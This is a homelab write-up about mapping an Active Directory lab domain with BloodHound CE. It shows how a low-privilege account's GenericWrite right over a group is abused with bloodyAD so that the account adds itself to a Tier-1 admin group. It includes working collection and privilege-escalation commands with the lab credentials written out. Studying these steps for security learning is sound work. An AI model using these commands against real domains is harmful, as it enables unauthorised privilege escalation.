---
title: "GenericWrite Abuse with BloodHound"
description: "How to abuse GenericWrite on a group object"
date: 2026-11-20
status: WIP
featured: true
order: 2
stack: ["Active Directory", "Windows Server 2022", "KVM/libvirt"]
---




### What BloodHound does

AD is a directory of thousands of objects (users, groups, machines) linked by relationships: membership, rights (ACLs), open sessions, etc. These relationships are scattered across attributes, security descriptors, and the machines themselves. BloodHound turns them into a **graph**:

- **Nodes**: users, groups, computers, OUs, domains.
- **Edges**: `MemberOf`, `GenericWrite`, `AdminTo`, `HasSession`, etc.
- **Question asked**: "does a path of edges exist between this object and a high-value object?"

The flow happens in three steps:

1. A **collector** queries AD, then writes JSON files into a zip.
2. The zip is **ingested** into BloodHound's database.
3. The **web interface** queries the graph.

The collector doesn't perform any attack. It issues read-only queries using an ordinary domain account. That's why a simple low-privilege account is enough to map the entire domain.

### The three collectors

| Collector | Where it runs | Note |
| --------- | -------------- | ---- |
| SharpHound | Windows (.NET) | The official collector, the most complete |
| `bloodhound-ce-python` | Linux | The one we use, since it doesn't require any domain-joined machine |
| RustHound-CE | Linux | Fast alternative written in Rust |

Our attacking machine will be the Kali host.

### Deploying BloodHound CE (Docker on Kali)

Docker and Compose are already clean on your machine, so let's keep going.

bash

```bash
mkdir -p ~/bloodhound && cd ~/bloodhound
curl -L https://ghst.ly/getbhce -o docker-compose.yml
docker compose pull
docker compose up -d
```

The file launches three services:

- **graph-db**: neo4j, the graph database.
- **app-db**: PostgreSQL, which stores users, settings, and ingestion metadata.
- **bloodhound**: the web app and API, on port 8080.

Then grab the initial password, randomly generated on first startup:

![](/images/projects/ad/ad-homelab-1/bloodhound-1.png)

Then log in to the web portal at http://localhost:8080/ui/login with email: admin@example.com and the password found above.

Change the password for next time:

![](/images/projects/ad/ad-homelab-1/bloodhound-2.png)

### Running the collection

bash

```bash
sudo apt install bloodhound-ce-python
```

First check that the command responds: `bloodhound-ce-python -h`.

==🔴A single domain account, found or compromised, is enough to map the entire domain==

Here we have at our disposal dcorner:aduser

bash

```bash
cd ~/bloodhound
bloodhound-ce-python -d corp.lab -u dcorner -p 'aduser@2022' \
  -dc dc01.corp.lab -ns 192.168.10.10 -c All --zip
```

- `-d corp.lab`: the domain to map.
- `-u` / `-p`: the identity used to query the directory. The `dcorner` account is enough, since it's just an _Authenticated User_ that can read almost everything over LDAP. That's the realism of the exercise.

- `-dc dc01.corp.lab`: the domain controller to query. Make sure to use the **FQDN**, not the IP. Kerberos and the SPN depend on it, as you saw with the `ldap/localhost` issue.

- `-ns 192.168.10.10`: the DNS server to use. The tool does its own resolution (Python library), so we point it at the DC so it can find the domain's machines.

- `-c All`: collection methods. See below.
- `--zip`: bundles all the JSON files into a single zip, ready for ingestion.


**Collection methods** (`-c`):

- `Group`: group memberships.
- `ObjectProps`: object attributes.
- `ACL`: rights on objects.
- `Container`: OUs and containers.
- `Trusts`: trust relationships, useful for the rest of your HTB track.
- `LocalAdmin` and `Session`: these two don't go through LDAP. The collector connects to the machines (SMB/RPC) to find out who's a local admin and who has an open session.
- `DCOnly`: everything that can be done via the DC alone.
- `All`: everything, including what touches the machines.

```
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: corp.lab
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc01.corp.lab
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 3 computers
INFO: Connecting to LDAP server: dc01.corp.lab
INFO: Found 9 users
INFO: Found 61 groups
INFO: Found 2 gpos
INFO: Found 4 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: WS01.corp.lab
INFO: Querying computer: SRV01.corp.lab
INFO: Querying computer: DC01.corp.lab
INFO: Done in 00M 08S
INFO: Compressing output into 20261129032120_bloodhound.zip
```

20261129032120_bloodhound.zip: zip of the JSONs, ready to be ingested

### Ingesting and reading the graph

In the admin panel, upload the zip and wait for ingestion to turn ==🟢complete==.

![](/images/projects/ad/ad-homelab-1/bloodhound-3.png)

In the Explore tab, search for dcorner, then in the side panel, dcorner belongs to 8 groups, shown by its ==🟡Member Of== attribute.

![](/images/projects/ad/ad-homelab-1/bloodhound-4.png)

A bit further down, BloodHound uses the ==🟡Outbound Object Control== tag to flag the objects (here GG_TIER1_ADMINS@CORP.LAB) that dcorner has access to.

![](/images/projects/ad/ad-homelab-1/bloodhound-5.png)

This right that dcorner indirectly has over GG_TIER1_ADMIN@CORP.LAB is ==🟡GenericWrite==, and BloodHound shows us how to exploit it. The Linux Abuse tab explains how to abuse this right on Linux.

![](/images/projects/ad/ad-homelab-1/bloodhound-6.png)

### The raw Cypher query (Explore tab → Cypher)

To specifically verify that the `GenericWrite` edge is really in the database, independent of the UI:

cypher

```cypher
MATCH p=(u:User {name:'DCORNER@CORP.LAB'})-[:MemberOf*1..]->(g1:Group)-[:GenericWrite]->(g2:Group)
RETURN p
```

![](/images/projects/ad/ad-homelab-1/bloodhound-7.png)

### The exact mechanics

`GenericWrite` on a group object grants the right to write **all** of its unprotected attributes, including `member`. An AD security group stores its members as a list of DNs in that attribute, on the **group** object's side, not on the **user**'s side (contrary to what you might expect — the user doesn't have a directly editable "my groups" list; `memberOf` is computed back from the group side).

So to add `dcorner` to `GG_Tier1_Admins`, the operation is an **LDAP modify** of type `ADD` on the `member` attribute of the `GG_Tier1_Admins` object, with the full DN of `dcorner` as the value:

```
dn: CN=GG_Tier1_Admins,OU=Groups,DC=corp,DC=lab
changetype: modify
add: member
member: CN=dcorner,CN=Users,DC=corp,DC=lab
```

No password attack, no exploit: it's a protocol-legitimate write, just carried out by an account that shouldn't have had that right.

### Carrying out the operation with bloodyAD

bash

```bash
sudo apt install bloodyad   # if not already present
bloodyad --host dc01.corp.lab -d corp.lab -u dcorner -p 'aduser@2022' \
  add groupMember GG_Tier1_Admins dcorner
```

- `--host`: the DC, as an FQDN (same reason as for the collection: SPN/Kerberos).
- `add groupMember <group> <member>`: bloodyAD resolves the DNs itself from the names, no need to type them out.

### Verification

bash

```bash
bloodyad --host dc01.corp.lab -d corp.lab -u dcorner -p 'aduser@2022' \
  get object GG_Tier1_Admins --attr member
```

![](/images/projects/ad/ad-homelab-1/bloodhound-8.png)

==🟡CN=GG_Tier1_Admins== for dcorner — the operation worked.


Conclusion

BloodHound revealed, from a simple LDAP read with a low-privilege account, the path `dcorner → GG_HelpDesk → GG_HelpDesk_L1 —==🔴GenericWrite==→ GG_Tier1_Admins`. This `GenericWrite` granted the right to write the `member` attribute of the target group, which let `dcorner` add itself to it via `bloodyAD`, with no exploit and no password cracked.
